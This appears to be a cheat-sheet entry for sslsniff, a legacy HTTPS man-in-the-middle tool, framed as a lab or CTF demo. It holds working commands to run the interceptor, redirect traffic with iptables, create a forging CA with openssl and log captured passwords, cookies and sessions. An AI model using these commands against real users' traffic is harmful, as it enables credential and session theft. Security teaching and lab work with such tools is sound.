# Introduction
+ sslsniff is the original public SSL MITM tool — intercepts HTTPS with a fake certificate authority.
+ Largely legacy now (superseded by sslsplit/mitmproxy), but historically significant and still compiles.
+ It can listen on a port, present forged certs signed by your CA, and log passwords/cookies/sessions.
+ Still a nice small lab demo of why "always accept this cert" culture failed users.

# Commands
1. **Start sslsniff acting as a generic MITM CA authority on port 443:**
```bash
$ sslsniff -a -c /tmp/cert -p 443
```
+ `-a` = authority mode (generate per-host certs on the fly), `-c DIR` = cert directory/key, `-p PORT` = listen port.

2. **Point a browser or victim machine at sslsniff (NAT/proxy redirect):**
```bash
$ sudo iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-ports 443
```
+ On the same host as sslsniff this funnels traffic into your listener.

3. **Pre-generate a CA cert/key pair to use as authority certs:**
```bash
$ openssl req -x509 -newkey rsa:2048 -keyout /tmp/cert/ca.key -out /tmp/cert/ca.crt -nodes -days 365
```

4. **Target a specific browser you control for the demo (targeted mode):**
```bash
$ sslsniff -a -t -c /tmp/cert -p 443
```
+ `-t` = targeted mode — uses the first cert in the directory rather than faking per-domain.

## Options
+ `-a` — authority mode, forge a fresh certificate for each destination host.
+ `-t` — targeted mode, always present the single cert in the `-c` directory.
+ `-c DIR` — directory containing your CA cert/key (or targeted cert).
+ `-p PORT` — TCP port to bind the MITM listener on.
+ `-w LOGFILE` — log intercepted passwords/sessions to a file.

## Notes
+ Install on Kali: `apt install sslsniff` (may be pulled in from Kali's historical repo; modern Kali may have dropped it — check `apt search sslsniff`).
+ Arch: generally not packaged anymore — build from the old upstream source with `yay -S sslsniff(-git)` if it exists.
+ Software is old and unmaintained: prefer sslsplit for real deployments and mitmproxy for scripting.
+ Victim needs your CA installed, or every page will throw cert errors — same story as sslsplit.
+ Treat as a learning/CTF artefact rather than a production pentest tool.
